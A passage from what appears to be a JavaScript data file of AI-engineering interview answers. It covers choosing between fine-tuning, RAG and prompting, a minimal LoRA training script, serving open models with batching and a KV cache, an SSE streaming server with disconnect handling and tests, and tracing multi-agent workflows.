<p><b>Name the gap first.</b> Is the model missing knowledge (it doesn't know our refund policy) or behaviour (it knows how to answer but won't use our format)? These have different fixes.</p>
<div class="tbl"><table><thead><tr><th>Gap</th><th>Fix</th><th>Why</th></tr></thead><tbody>
<tr><td>Facts it doesn't have, or that change</td><td>RAG</td><td>Updates without retraining; citations; permissions</td></tr>
<tr><td>Behaviour it can do when told clearly</td><td>Prompting with examples</td><td>Cheapest to try and to change</td></tr>
<tr><td>Behaviour it won't do reliably, or a prompt too long to pay for on every request</td><td>Fine-tuning (LoRA)</td><td>Behaviour moves into the weights</td></tr></tbody></table></div>
<p><b>The experiment from Module 9.</b> The ticket assistant must answer in two lines, "Answer: …" then "Next step: …", because the app renders line 2 as a button. On 6 held-out questions: plain prompt 0/6; instructions plus two examples 1/6, at 170 prompt tokens instead of 35; LoRA fine-tune on 24 examples (rank 8, 93 seconds on a CPU) 5/6 with the short prompt. But the fine-tuned model also stated invented policy details, and the format leaked into unrelated questions: "What is the capital of France?" got "Answer: Paris. Next step: Search for it on a map." (Module 9, lesson 7).</p>
<p><b>Cost of the long prompt, illustrative.</b> 135 extra tokens × 100,000 requests a day × $3 per million = $40.50 a day on a large model; on a small model at $0.25, $3.38 a day. Whether a fine-tune pays back depends on that volume.</p>
<p><b>My recommendation for a support assistant:</b> RAG for every fact, a good prompt for behaviour, and a fine-tune only if evals show a behaviour gap the prompt cannot close, or a small model must replace a large one for cost. Often the answer is both: a fine-tuned format plus RAG for facts.</p>
<h4>Trade-offs</h4>
<ul><li><b>Fine-tuning:</b> shorter prompts and reliable behaviour, but training data to build, a model version to own, and forgetting to test.</li>
<li><b>RAG:</b> current and citable, but retrieval to build and maintain, and longer prompts.</li>
<li><b>Prompting:</b> fastest iteration, but every token is paid on every request and small models follow long prompts poorly.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Fine-tuning to teach the model your documents.</li>
<li>Deciding without an eval set and a measured best-prompt baseline.</li>
<li>Skipping general and safety evals after fine-tuning.</li>
<li>Treating it as either/or; combinations are common.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 250" role="img" aria-label="Format compliance on held-out questions: plain prompt, few-shot prompt, LoRA fine-tune"><text class="t-b" x="360" y="22" text-anchor="middle">Two-line 'Answer: / Next step:' format on 6 held-out questions (Qwen2.5-0.5B, M9)</text><text class="t-s" x="230" y="63" text-anchor="end">plain prompt (35 tok)</text><rect class="bar-warn" x="240" y="48" width="2" height="22"/><text class="t-s" x="248" y="63">0 / 6</text><text class="t-s" x="230" y="99" text-anchor="end">few-shot prompt (170 tok)</text><rect class="bar-ai" x="240" y="84" width="40" height="22"/><text class="t-s" x="286" y="99">1 / 6</text><text class="t-s" x="230" y="135" text-anchor="end">LoRA, 24 examples, 93 s CPU</text><rect class="bar-ok" x="240" y="120" width="200" height="22"/><text class="t-s" x="446" y="135">5 / 6, but invented policy facts</text><text class="t-s" x="360" y="182" text-anchor="middle">Behaviour (a format) moved into the weights; facts did not. Facts belong in RAG.</text><text class="t-s" x="360" y="200" text-anchor="middle">After the fine-tune 'capital of France?' got 'Answer: Paris. Next step: Search for it on a map.'</text></svg>`, cap: "Real results from AI Module 9 on six held-out questions. Fine-tuning fixed the format, which is behaviour; it did not supply facts, which is RAG's job." },
      follow: [
        "When would you fine-tune for knowledge? → Almost never for changing facts; sometimes for stable domain vocabulary, always paired with RAG.",
        "What about distillation? → Train a small model on a large model's outputs for one narrow task; check it on the same eval set (AI Module 9, lesson 11).",
        "How do you know a fine-tune didn't break something? → Re-run general, safety and format evals against the base model (AI Module 9, lesson 7)."
      ]
    },
    {
      q: "Fine-tune a small model with LoRA on 5K examples",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #20",
      a: `<h4>Short answer</h4>
<p>"Freeze the base model and train LoRA adapters, rank 8 to 16 on all the linear layers, which is under 1% of the weights. Format every example with the model's own chat template, compute loss only on the answer tokens, hold out a validation split, and pick the checkpoint by a task eval, not the training loss. I'd do a tiny run first to catch template and data bugs, then compare the result with the base model on the task, general and safety evals."</p>
<h4>Full answer</h4>
<p><b>What LoRA is.</b> LoRA (Low-Rank Adaptation) keeps each pretrained weight matrix W frozen and learns a small update B·A beside it. For one 896 × 896 matrix in Qwen2.5-0.5B (802,816 numbers), rank 8 adds A (8 × 896) and B (896 × 8): 14,336 numbers. On all seven linear layers in every block that is 4,399,104 trainable parameters, 0.88% of the model (Module 9, lesson 4).</p>
<p><b>1. Data (most of the work).</b> Deduplicate, remove contradictory answers, and check lengths against the context you will train with. Split about 90 / 5 / 5 into train, validation and a test set you never tune on. Format exactly as the model will see it in production: same system prompt, same chat template.</p>
<p><b>2. Loss masking.</b> Set the labels of all prompt tokens to −100 so only the answer is learned; otherwise the model spends capacity learning to reproduce questions.</p>
<p><b>3. Settings to start from:</b> r = 8 or 16, alpha = 2r, learning rate 2e-4, 1 to 3 epochs for 5K examples, evaluate every few hundred steps, keep the best checkpoint.</p>
<p><b>4. Memory and time.</b> For an 8B model, LoRA on a 16-bit base needs about 16.2 GB for weights and training state, QLoRA (4-bit base) about 4.35 GB, before activations (Module 9, lesson 5). Time from the course run: 40 steps × batch 4 = 160 example passes in 92.7 s on a CPU, about 0.58 s per short example. 5,000 examples × 2 epochs × 0.58 s ≈ 1.6 hours on that CPU for short examples; a GPU is far faster, and longer examples cost proportionally more.</p>
<p><b>5. Watch the validation curve.</b> In Module 9, lesson 6, validation loss fell from 3.52 to 1.77 at step 20 and then rose to 2.51 by step 40 while training loss kept falling: overfitting on 24 examples. Our minimal script, run for 10 steps on 6 examples, shows the same thing in miniature:</p>
<pre class="snip">step 5 train 1.610 val 2.698
step 10 train 0.333 val 4.037
{"trainable_params": 4399104, "train_examples": 5, "val_examples": 1, "seconds": 19.5, "best_val": 2.698, "best_step": 5}</pre>
<p>It reports the same 4,399,104 trainable parameters as the course run, and keeps the step-5 checkpoint because validation got worse after it.</p>
<p><b>6. Evaluate.</b> Task metric on the test set (the course's format compliance went from 0/6 to 5/6), plus general and safety prompts against the base model, because the format leaked into unrelated answers (Module 9, lesson 7).</p>
<p><b>7. Serve.</b> The adapter file was 17.6 MB; merging it into the base took 0.1 s and changed logits by at most 8.41e-04 (Module 9, lesson 12). Merge for one model, or keep adapters separate to serve many on one base.</p>
<h4>Trade-offs</h4>
<ul><li><b>Rank:</b> higher rank fits more, needs more data and memory; sweep 8, 16, 32 against validation.</li>
<li><b>LoRA vs full fine-tune:</b> full tuning can reach higher quality with lots of data, at many times the GPU memory (128 GB of state for an 8B model).</li>
<li><b>QLoRA:</b> fits a consumer GPU; slower steps and a small quality cost from 4-bit weights.</li></ul>
<h4>Common mistakes</h4>
<ul><li>A training template different from the serving template.</li>
<li>Loss on the prompt tokens.</li>
<li>Choosing the final checkpoint instead of the best one.</li>
<li>Loading an adapter on a different base model revision: it runs without an error and produces nonsense.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 270" role="img" aria-label="Training and validation loss of the real LoRA run; validation bottoms at step 20"><text class="t-b" x="360" y="20" text-anchor="middle">Real LoRA run on Qwen2.5-0.5B (r=8, 24 examples, 40 steps, M9 L6): validation loss</text><path class="ln" d="M 80 220 L 640 220"/><path class="ln" d="M 80 220 L 80 60"/><path class="ln" d="M 80 66.0876 L 150 162.301 L 220 181.958 L 290 197.554 L 360 199.49 L 430 191.39 L 500 175.581 L 570 168.114 L 640 143.078"/><rect class="bar-ai" x="77" y="63.0876" width="6" height="6"/><text class="t-s" x="80" y="58.0876" text-anchor="middle">3.52</text><text class="t-s" x="80" y="234" text-anchor="middle">0</text><rect class="bar-ai" x="147" y="159.301" width="6" height="6"/><text class="t-s" x="150" y="154.301" text-anchor="middle">2.26</text><text class="t-s" x="150" y="234" text-anchor="middle">5</text><rect class="bar-ai" x="217" y="178.958" width="6" height="6"/><text class="t-s" x="220" y="173.958" text-anchor="middle">2.00</text><text class="t-s" x="220" y="234" text-anchor="middle">10</text><rect class="bar-ai" x="287" y="194.554" width="6" height="6"/><text class="t-s" x="290" y="189.554" text-anchor="middle">1.79</text><text class="t-s" x="290" y="234" text-anchor="middle">15</text><rect class="bar-warn" x="357" y="196.49" width="6" height="6"/><text class="t-s" x="360" y="191.49" text-anchor="middle">1.77</text><text class="t-s" x="360" y="234" text-anchor="middle">20</text><rect class="bar-ai" x="427" y="188.39" width="6" height="6"/><text class="t-s" x="430" y="183.39" text-anchor="middle">1.88</text><text class="t-s" x="430" y="234" text-anchor="middle">25</text><rect class="bar-ai" x="497" y="172.581" width="6" height="6"/><text class="t-s" x="500" y="167.581" text-anchor="middle">2.08</text><text class="t-s" x="500" y="234" text-anchor="middle">30</text><rect class="bar-ai" x="567" y="165.114" width="6" height="6"/><text class="t-s" x="570" y="160.114" text-anchor="middle">2.18</text><text class="t-s" x="570" y="234" text-anchor="middle">35</text><rect class="bar-ai" x="637" y="140.078" width="6" height="6"/><text class="t-s" x="640" y="135.078" text-anchor="middle">2.51</text><text class="t-s" x="640" y="234" text-anchor="middle">40</text><text class="t-s" x="360" y="254" text-anchor="middle">step · lowest at step 20 (1.77), then rising: pick checkpoints by the task eval and validation curve</text></svg>`, cap: "Validation loss of the real LoRA run in AI Module 9, lesson 6. It bottoms at step 20 and rises as the model starts memorising the 24 training examples." },
      code: [
        { t: "lora_min.py: chat template, answer-only loss, validation, best checkpoint (run for 10 steps)", lang: "Python", src: String.raw`"""Minimal LoRA fine-tune: chat template, loss only on the answer, held-out validation, best checkpoint.
Same settings as Module 9 lesson 6. For 5K examples, pass a JSONL file of {"q": ..., "a": ...} lines."""
import json
import random
import sys
import time
import torch
from transformers import AutoTokenizer, AutoModelForCausalLM
from peft import LoraConfig, get_peft_model

M, SYSTEM = "Qwen/Qwen2.5-0.5B-Instruct", "You are TicketDesk, the ticket assistant for Riverside FC."
DEMO = [("Can I get a refund if the match is postponed?", "Answer: Yes, tickets for postponed matches can be refunded.\nNext step: Request it in the Tickets section of the app."),
        ("Where do I collect my season card?", "Answer: At the ticket office by the North Gate.\nNext step: Bring photo ID."),
        ("Can I bring a flag?", "Answer: Yes, flags are allowed in every stand.\nNext step: Keep it under 1 m by 2 m."),
        ("Is there parking for disabled fans?", "Answer: Yes, Car Park P1 has accessible bays.\nNext step: Book a bay in the app."),
        ("How do I transfer a ticket?", "Answer: Use Transfer in the Tickets section.\nNext step: Enter your friend's fan account email."),
        ("Do kiosks take cash?", "Answer: No, the stadium is cashless.\nNext step: Pay by card, phone or watch.")]
torch.manual_seed(0)
random.seed(0)
tok = AutoTokenizer.from_pretrained(M)
model = AutoModelForCausalLM.from_pretrained(M, dtype=torch.float32)
data = [tuple(json.loads(l).values()) for l in open(sys.argv[1])] if len(sys.argv) > 1 else DEMO
random.shuffle(data)
n_val = max(1, len(data) // 10)
val, train = data[:n_val], data[n_val:]


def encode(q, a):
    p = tok.apply_chat_template([{"role": "system", "content": SYSTEM}, {"role": "user", "content": q}],
                                tokenize=False, add_generation_prompt=True)
    pids = tok(p, add_special_tokens=False).input_ids
    aids = tok(a + "<|im_end|>", add_special_tokens=False).input_ids
    return pids + aids, [-100] * len(pids) + aids          # -100: no loss on the prompt


def batch(pairs):
    enc = [encode(q, a) for q, a in pairs]
    L = max(len(i) for i, _ in enc)
    ids = torch.full((len(enc), L), tok.pad_token_id)
    lab = torch.full((len(enc), L), -100)
    att = torch.zeros((len(enc), L), dtype=torch.long)
    for k, (i, l) in enumerate(enc):
        ids[k, :len(i)], lab[k, :len(l)], att[k, :len(i)] = torch.tensor(i), torch.tensor(l), 1
    return dict(input_ids=ids, attention_mask=att, labels=lab)


cfg = LoraConfig(r=8, lora_alpha=16, lora_dropout=0.0, task_type="CAUSAL_LM",
                 target_modules=["q_proj", "k_proj", "v_proj", "o_proj", "gate_proj", "up_proj", "down_proj"])
model = get_peft_model(model, cfg)
trainable = sum(p.numel() for p in model.parameters() if p.requires_grad)
opt = torch.optim.AdamW([p for p in model.parameters() if p.requires_grad], lr=2e-4)
steps, bs, best = int(sys.argv[2]) if len(sys.argv) > 2 else 10, 4, (9e9, 0)
t0 = time.time()
for step in range(1, steps + 1):
    model.train()
    loss = model(**batch(random.sample(train, min(bs, len(train))))).loss
    opt.zero_grad()
    loss.backward()
    opt.step()
    if step % 5 == 0:
        model.eval()
        with torch.no_grad():
            v = model(**batch(val)).loss.item()
        if v < best[0]:
            best = (v, step)
            model.save_pretrained("adapter-best")           # keep the best checkpoint, not the last
        print("step %d train %.3f val %.3f" % (step, loss.item(), v))
print(json.dumps({"trainable_params": trainable, "train_examples": len(train), "val_examples": len(val),
                  "seconds": round(time.time() - t0, 1), "best_val": round(best[0], 3), "best_step": best[1]}))` }
      ],
      follow: [
        "How many examples do you need? → Depends on the task; for a format, dozens can work (24 did here); for a new skill, thousands. Plot quality against data size on a small sweep.",
        "How do you prevent forgetting? → Mix in some general instruction data, keep epochs low, and test general prompts before and after.",
        "LoRA on which modules? → All linear layers is a strong default; attention-only uses fewer parameters (540,672 at r=8 here) and often fits less."
      ]
    },
    {
      q: "Serve an open model at scale with batching, KV cache, and quantization",
      l: "system design",
      src: "LinkedIn · 25 AI engineer problems #21",
      a: `<h4>Short answer</h4>
<p>"Use a serving engine with continuous batching and a paged KV cache, such as vLLM, on GPUs sized for weights plus KV cache for the concurrent sequences you need, quantized only if evals hold. Put it behind a gateway with a queue, autoscale on queue length, and load-test with real prompt and output lengths against a p95 latency target. Batching is the throughput lever: on our CPU, 16 requests at once produced 73.1 tokens/s against 9.1 for one; the KV cache is then what limits how many fit."</p>
<h4>Full answer</h4>
<p><b>Clarify.</b> Model size, requests per second at peak, typical prompt and output lengths, the latency target, and whether traffic is steady (self-hosting pays only at high, steady utilisation; Module 7, lesson 8).</p>
<p><b>Why batching works.</b> Decode reads every weight to produce one token. If 16 sequences share a step, the weights are read once for all of them. Module 7, lesson 6 measured it on Qwen2.5-0.5B on a CPU: total throughput 9.1 → 73.1 tokens/s (8.0×), per-request speed 9.1 → 4.6 tokens/s. More throughput per machine, slower per user. On GPUs the effect is usually larger; we did not run a GPU, so no GPU numbers here.</p>
<p><b>Continuous batching</b> adds and removes sequences at every decode step instead of waiting for a whole batch to finish, so short answers do not wait for long ones.</p>
<p><b>Memory: the real limit</b> (8B model with Llama-3-8B's shape; 80 GB GPU assumed):</p>
<div class="worked">weights: 8B × 2 bytes = 16 GB (16-bit), or 4 GB (4-bit)<br>KV cache per token: 2 × 32 layers × 8 KV heads × 128 dims × 2 bytes = 131,072 bytes = 128 KiB<br>per 8,192-token sequence: 128 KiB × 8,192 = 1.0 GiB<br>free for KV: 80 × 0.9 − 16 = 56.0 GB → about 52 sequences at 8k context, 208 at 2k</div>
<p>Paged attention (vLLM's PagedAttention) allocates KV memory in small blocks as sequences grow, instead of reserving the maximum length up front, so far more sequences fit, and shared prefixes (one system prompt) can be stored once. Grouped-query attention helps too: Qwen2.5-0.5B has 14 query heads but only 2 KV heads, so its KV cache is 12,288 bytes per token at 16-bit (Module 3, lesson 8).</p>
<p><b>Quantization.</b> Fewer bits per weight means less memory and fewer bytes to read per decode step. Module 7, lesson 7's one-line int8 quantization halved the saved weights (1,976 → 1,039 MB) but changed the greedy answer on all 4 test prompts, one of them into nonsense. Use formats your engine supports and others have tested, then treat the quantized model as a new model: full eval set, hard slices (numbers, other languages), canary.</p>
<p><b>Deployment</b> (Module 7, lesson 9): GPU nodes reserved for model pods with taints and tolerations, weights loaded from a volume rather than baked into the image, startup and readiness probes so traffic arrives only once the model is loaded, autoscaling on queue length or TTFT rather than CPU, warm replicas because new ones take minutes, and separate priorities for interactive and batch traffic.</p>
<h4>Trade-offs</h4>
<ul><li><b>Batch size vs per-user latency:</b> tune max concurrent sequences against p95 TTFT and tokens per second per user.</li>
<li><b>Quantization vs quality,</b> measured on your evals.</li>
<li><b>Context length vs concurrency:</b> doubling max context roughly halves how many long sequences fit.</li>
<li><b>Self-host vs API:</b> control and data residency versus GPU operations and idle cost.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Serving with a plain generate loop instead of an engine with continuous batching.</li>
<li>Load-testing with short prompts when production prompts are 8,000-token RAG contexts.</li>
<li>Sizing GPUs for weights only and forgetting the KV cache.</li>
<li>Autoscaling on CPU utilisation, which says nothing about GPU queueing.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 340" role="img" aria-label="Serving an open 8B model with continuous batching, paged KV cache and quantization"><rect class="n" x="14" y="130" width="110" height="60" rx="8"/><text class="t-b" x="69" y="156" text-anchor="middle">Clients</text><text class="t-s" x="69" y="172" text-anchor="middle">streaming</text><rect class="n-ai" x="150" y="130" width="130" height="60" rx="8"/><text class="t-b" x="215" y="156" text-anchor="middle">Gateway</text><text class="t-s" x="215" y="172" text-anchor="middle">quotas, queue</text><rect class="zone" x="304" y="30" width="410" height="260" rx="8"/><text class="t-s" x="312" y="44">GPU node (80 GB, assumed)</text><rect class="n-ok" x="320" y="56" width="380" height="60" rx="8"/><text class="t-b" x="510" y="82" text-anchor="middle">Engine: continuous batching</text><text class="t-s" x="510" y="98" text-anchor="middle">measured on CPU: batch 1 → 16 = 9.1 → 73.1 tok/s</text><rect class="n-fde" x="320" y="132" width="184" height="70" rx="8"/><text class="t-b" x="412" y="155" text-anchor="middle">Weights (8B)</text><text class="t-s" x="412" y="171" text-anchor="middle">16 GB at 16-bit</text><text class="t-s" x="412" y="187" text-anchor="middle">4 GB at 4-bit</text><rect class="n-iq" x="516" y="132" width="184" height="70" rx="8"/><text class="t-b" x="608" y="155" text-anchor="middle">Paged KV cache</text><text class="t-s" x="608" y="171" text-anchor="middle">128 KiB per token</text><text class="t-s" x="608" y="187" text-anchor="middle">1 GiB per 8k sequence</text><rect class="n" x="320" y="216" width="380" height="60" rx="8"/><text class="t-b" x="510" y="242" text-anchor="middle">Capacity (derived)</text><text class="t-s" x="510" y="258" text-anchor="middle">≈56 GB free → ≈52 sequences at 8k, ≈208 at 2k</text><path class="ar" d="M 124 160 L 146 160"/><path class="ar" d="M 280 160 L 316 160"/><text class="t-s" x="360" y="318" text-anchor="middle">KV bytes/token = 2 × 32 layers × 8 KV heads × 128 dims × 2 bytes (Llama-3-8B shape) = 131,072</text></svg>`, cap: "One GPU node with the derived memory budget. The batching numbers were measured on a CPU in AI Module 7; the GPU size and model shape are stated assumptions." },
      follow: [
        "What is speculative decoding? → A small draft model proposes several tokens and the large model verifies them in one pass; it speeds up decode when the draft is usually right.",
        "Prefix caching? → Reuse the KV cache for a shared prompt prefix across requests; it cuts TTFT for long, repeated system prompts.",
        "How many GPUs do you need? → Peak output tokens per second ÷ measured tokens per second per GPU at your latency target, plus headroom; check KV memory separately."
      ]
    },
    {
      q: "Stream responses over SSE and handle disconnects",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #22",
      a: `<h4>Short answer</h4>
<p>"Send tokens as server-sent events, each with an id, flush every write, disable proxy buffering, and send heartbeats during pauses. On disconnect, pick a policy per route: cancel the upstream provider stream so you stop paying for tokens nobody reads, or finish into a buffer so the client can reconnect with Last-Event-ID and resume without gaps. Our local server stopped at 7 of 90 tokens after the client left, and a resume replayed events 6 to 90 with no gap and no duplicate."</p>
<h4>Full answer</h4>
<p><b>The format.</b> Server-sent events (SSE) are a long-lived HTTP response with content type <code>text/event-stream</code>; each event is a few text lines such as <code>id: 6</code> and <code>data: …</code>, ended by a blank line. The browser's EventSource reconnects automatically and sends the last id it saw in a <code>Last-Event-ID</code> header. (The protocol itself, and how it compares with WebSockets, is taught in System design fundamentals, lesson 2.)</p>
<p><b>How a server notices a disconnect.</b> It doesn't, until it next writes to the closed connection. In Module 2, lesson 4 the server raised BrokenPipeError after 6 events and stopped at 9 of 90 tokens. Our server here behaves the same:</p>
<pre class="snip">tests passed
{
 "cancel": {
  "client_read": 5,
  "server_generated": 7,
  "allowed": 90
 },
 "finish_resume": {
  "first_connection": 5,
  "after_reconnect": 85,
  "resumed_from": 5
 }
}</pre>
<p><b>Two policies.</b> <i>Cancel:</i> on a write error, close the upstream generator (for a provider, close its stream; that is how you tell it to stop, and you are billed for what was generated before that). Here generation stopped at 7 of 90 tokens. <i>Finish and resume:</i> keep generating into a buffer keyed by stream id; when the client reconnects with <code>Last-Event-ID: 5</code>, replay from event 6. Here the reconnect received 85 events, exactly 6 to 90. Chat products often use the second for answers worth keeping (the message is saved anyway), and the first for expensive, throwaway generations.</p>
<p><b>Production details.</b></p>
<ul><li><b>Proxies:</b> a buffering reverse proxy turns the stream into one block at the end. Disable buffering for streaming routes (our server sends <code>X-Accel-Buffering: no</code> for nginx).</li>
<li><b>Idle timeouts:</b> send a comment line (<code>: ping</code>) every few seconds while a reasoning model thinks.</li>
<li><b>Errors after 200 OK:</b> the status is sent before the first token, so a mid-stream failure must be an error event the client understands.</li>
<li><b>Several servers:</b> the resume buffer must live somewhere every instance can read (for example Redis with a TTL), or reconnects must stick to the same instance.</li>
<li><b>Usage and billing:</b> record the final usage from the provider's last event; deltas do not carry it.</li></ul>
<h4>Trade-offs</h4>
<ul><li><b>Cancel vs finish:</b> cost saved versus an answer that survives a train tunnel.</li>
<li><b>SSE vs WebSockets:</b> SSE is one-way, plain HTTP and easy through proxies; WebSockets are two-way, useful when the client sends mid-stream (for example "stop").</li>
<li><b>Buffer retention:</b> longer TTL means more reliable resume and more memory.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Not propagating the browser's disconnect to the provider, so generation runs to the end.</li>
<li>Events without ids, so a reconnect restarts or duplicates the answer.</li>
<li>Parsing partial JSON or tool calls from the stream before the block is complete.</li>
<li>Assuming each delta is a whole word or a whole UTF-8 character.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 300" role="img" aria-label="Two disconnect policies for a streamed answer, from our local server run"><text class="t-b" x="360" y="20" text-anchor="middle">Our stdlib SSE server, fake model at one token per 20 ms, 90-token answer</text><text class="t-b" x="14" y="56">cancel</text><rect class="bar-ok" x="90" y="44" width="30" height="18"/><rect class="bar-warn" x="120" y="44" width="12" height="18"/><text class="t-s" x="140" y="58">client read 5, closed; server noticed on a write and stopped at 7 of 90 tokens</text><text class="t-b" x="14" y="116">finish</text><rect class="bar-ok" x="90" y="104" width="30" height="18"/><rect class="bar-ai" x="120" y="104" width="510" height="18"/><text class="t-s" x="360" y="144" text-anchor="middle">client read 5, closed; server kept generating into a buffer (blue)</text><text class="t-b" x="14" y="186">resume</text><rect class="bar-m" x="90" y="174" width="30" height="18"/><rect class="bar-ok" x="120" y="174" width="510" height="18"/><text class="t-s" x="360" y="214" text-anchor="middle">reconnect with Last-Event-ID: 5 → events 6–90 replayed, no gap, no duplicate</text><text class="t-s" x="360" y="250" text-anchor="middle">cancel = stop paying for tokens nobody reads; finish = the answer survives a flaky mobile network.</text><text class="t-s" x="360" y="270" text-anchor="middle">Each id: line is the event number the browser sends back on reconnect.</text></svg>`, cap: "Our two disconnect policies on a local server: cancel stops generation within a couple of tokens of the next write; finish keeps a buffer that a reconnect with Last-Event-ID replays exactly." },
      code: [
        { t: "sse_server.py: SSE with event ids, cancel or finish on disconnect, Last-Event-ID resume", lang: "Python", src: String.raw`import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

STREAMS = {}   # stream id -> {"tokens": [...], "done": bool, "generated": int, "stopped_by": str}


def fake_model(n_tokens=90, delay=0.02):
    """Stands in for the provider stream: one token every 20 ms."""
    for i in range(n_tokens):
        time.sleep(delay)
        yield "tok%d " % (i + 1)


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def send_event(self, n, text):
        self.wfile.write(("id: %d\ndata: %s\n\n" % (n, text)).encode())
        self.wfile.flush()

    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        sid, policy = q["stream"][0], q.get("on_disconnect", ["cancel"])[0]
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("X-Accel-Buffering", "no")        # tell nginx not to buffer
        self.end_headers()
        last = int(self.headers.get("Last-Event-ID", 0))
        if sid in STREAMS:                                  # reconnect: replay from the buffer
            return self.replay(STREAMS[sid], last)
        s = STREAMS[sid] = {"tokens": [], "done": False, "generated": 0, "stopped_by": ""}
        upstream, client_gone = fake_model(), False
        for tok in upstream:
            s["tokens"].append(tok)
            s["generated"] += 1
            if client_gone:
                continue                                    # policy "finish": keep filling the buffer
            try:
                self.send_event(len(s["tokens"]), tok)
            except (BrokenPipeError, ConnectionResetError):
                client_gone = True
                if policy == "cancel":
                    upstream.close()                        # closing the provider stream stops billing
                    s["stopped_by"] = "client disconnect"
                    return
        s["done"], s["stopped_by"] = True, "finished"
        if not client_gone:
            self.wfile.write(b"event: done\ndata: {}\n\n")

    def replay(self, s, last):
        n = last
        while True:
            while n < len(s["tokens"]):
                n += 1
                self.send_event(n, s["tokens"][n - 1])
            if s["done"] or s["stopped_by"]:
                break
            time.sleep(0.01)
        self.wfile.write(b"event: done\ndata: {}\n\n")


def start(port=0):
    srv = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv` },
        { t: "test_sse.py: raw-socket client that disconnects after 5 events, then resumes", lang: "Python", src: String.raw`import json
import socket
import sys
import time
import sse_server


def read_events(port, path, n_max, last_id=None):
    """Minimal SSE client: returns the ids it read, then closes the socket."""
    s = socket.create_connection(("127.0.0.1", port))
    hdr = "GET %s HTTP/1.1\r\nHost: x\r\nAccept: text/event-stream\r\n" % path
    if last_id is not None:
        hdr += "Last-Event-ID: %d\r\n" % last_id
    s.sendall((hdr + "\r\n").encode())
    buf, ids, done = b"", [], False
    while len(ids) < n_max and not done:
        chunk = s.recv(4096)
        if not chunk:
            break
        buf += chunk
        while b"\n\n" in buf:
            block, buf = buf.split(b"\n\n", 1)
            for line in block.decode().splitlines():
                if line.startswith("id: "):
                    ids.append(int(line[4:]))
                if line.startswith("event: done"):
                    done = True
    s.close()
    return ids[:n_max], done


def wait_until(cond, timeout=5):
    t = time.time()
    while not cond() and time.time() - t < timeout:
        time.sleep(0.01)


def test_cancel_on_disconnect(port):
    ids, _ = read_events(port, "/chat?stream=a&on_disconnect=cancel", 5)
    st = sse_server.STREAMS["a"]
    wait_until(lambda: st["stopped_by"])
    assert ids == [1, 2, 3, 4, 5] and st["stopped_by"] == "client disconnect"
    assert st["generated"] < 90
    return {"client_read": len(ids), "server_generated": st["generated"], "allowed": 90}


def test_finish_and_resume(port):
    ids1, _ = read_events(port, "/chat?stream=b&on_disconnect=finish", 5)
    ids2, done = read_events(port, "/chat?stream=b", 1000, last_id=ids1[-1])
    assert ids1 + ids2 == list(range(1, 91)) and done          # no gap, no duplicate
    return {"first_connection": len(ids1), "after_reconnect": len(ids2), "resumed_from": ids1[-1]}


if __name__ == "__main__":
    srv = sse_server.start()
    port = srv.server_address[1]
    res = {"cancel": test_cancel_on_disconnect(port), "finish_resume": test_finish_and_resume(port)}
    print("tests passed")
    print(json.dumps(res, indent=1))
    json.dump(res, open(sys.argv[1], "w"), indent=1)
    srv.shutdown()` }
      ],
      follow: [
        "How does the browser resume? → EventSource reconnects automatically and sends Last-Event-ID; with fetch-based streaming you send it yourself.",
        "How do you stop generation when the user clicks Stop? → A separate request that cancels the stream id server-side, or close the connection under the cancel policy.",
        "Why not poll? → Polling adds latency and load; SSE pushes each token as it is produced."
      ]
    },
    {
      q: "Trace every step of a multi-agent workflow",
      l: "system design",
      src: "LinkedIn · 25 AI engineer problems #23",
      a: `<h4>Short answer</h4>
<p>"One trace per user request, carried through every agent, model call and tool call. A root span for the request, a span per agent turn, child spans for each model call with model, prompt version, input and output tokens and stop reason, and for each tool call with its name, the ids it used, result status and idempotency key; hand-offs are spans that record exactly which fields were passed. I'd use OpenTelemetry with its generative-AI conventions so any backend can read it, redact user text, and alert on cost and step outliers per run."</p>
<h4>Full answer</h4>
<p><b>What a trace is.</b> A trace is the full record of one request; each span is one timed step with a name, start and end time, a parent, and attributes (key-value facts). Module 5, lesson 8 traced one real RAG request: 8,508 ms in total, BM25 0.3 ms, dense retrieval 384 ms, rerank 1,109 ms, and the model call 7,009 ms (82%), with chunk ids and token counts as attributes. Without the retrieval spans you could not tell a retrieval miss from a generation miss on a complaint.</p>
<p><b>For multiple agents, the same tree, deeper.</b></p>
<ul><li><b>Root span:</b> the user request, with a run id, user hash, route, versions of prompts and tools.</li>
<li><b>Agent spans:</b> one per agent turn (triage, refunds, tickets), with the agent's name and version.</li>
<li><b>Model-call spans:</b> model id, input and output tokens, stop reason, latency; prompt text only if policy allows, redacted.</li>
<li><b>Tool spans:</b> tool name, argument ids (booking id, amount), result status, idempotency key, guard decisions (blocked by policy, sent for approval).</li>
<li><b>Hand-off spans:</b> which agent handed to which, the reason, and the fields passed. Hand-offs are where context gets lost (Module 6, lesson 9), so record the contract.</li></ul>
<p><b>Propagation.</b> Inside one process, the tracing library keeps the current span. Across services, pass the W3C <code>traceparent</code> header; across queues, put the trace context in message metadata. Every log line carries the trace id.</p>
<p><b>What you do with it.</b> Debug one bad run end to end; compute cost and steps per run and alert on the 99th percentile (the looping agent in question 11 would stand out at 6,080 input tokens); sample traces for grading and turn failures into eval tasks (Module 5, lesson 9); measure guard interventions and approval rates (Module 6, lesson 10).</p>
<p><b>Privacy and volume.</b> Traces hold user text, so redact PII before export (question 18), set retention, and restrict access. Keep every error and slow run; sample the normal ones.</p>
<h4>Trade-offs</h4>
<ul><li><b>Detail vs cost and privacy:</b> full prompts in spans make debugging easy and storage, access control and PII risk harder.</li>
<li><b>Standard conventions vs a vendor's agent tracing:</b> portable but more setup, versus quick dashboards tied to one tool.</li>
